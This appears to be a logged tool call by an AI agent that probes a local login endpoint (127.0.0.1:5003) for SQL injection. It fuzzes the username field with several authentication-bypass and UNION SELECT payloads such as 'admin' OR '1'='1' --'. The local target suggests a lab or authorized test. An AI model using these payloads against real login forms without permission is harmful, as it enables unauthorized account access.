# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"username\":{{=json=}},\"password\":\"x\"}","concurrent":1,"content-type":"application/json","fuzztag":true,"method":"POST","timeout":10,"url":"http://127.0.0.1:5003/login","variables":{"json":["\"admin' --\"","\"admin' OR '1'='1' --\"","\"admin' OR 1=1 --\"","\"' OR 1=1 --\"","\"admin\\\" OR 1=1 --\"","\"admin'/*\"","\"nonexistent' UNION SELECT 1 --\""]}},"identifier":"login_sqli_probe"}
```

